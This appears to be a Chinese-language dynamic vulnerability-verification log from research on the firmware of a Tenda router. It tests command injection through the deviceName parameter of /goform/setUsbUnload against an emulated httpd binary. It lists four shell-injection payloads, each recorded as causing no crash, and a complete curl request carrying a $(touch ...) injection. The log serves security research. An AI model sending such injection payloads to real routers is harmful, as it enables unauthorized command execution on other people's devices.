# 动态验证（待人工复核）

- 目标：`/home/vboxuser/ac15-rootfs/bin/httpd-ac18`
- 架构 / 运行时：armel / chroot+qemu-arm
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全。

## 链 0 · `formsetUsbUnload` → doSystemCmd[ci]

- 结论：**未打出崩溃**
- 源：sub_2BA8C(deviceName) · via `v3` · 端点 `/goform/setUsbUnload`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `deviceName` = `x'$(touch /tmp…（32B）` | 未崩溃 |  |
| `deviceName` = `x''touch /tmp/…（31B）` | 未崩溃 |  |
| `deviceName` = `x'
touch /tmp/…（31B）` | 未崩溃 |  |
| `deviceName` = `x'
touch /tmp/…（30B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/setUsbUnload" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "deviceName=x%27%24%28touch%20/tmp/tenda_dyn_proof%29%27"
```

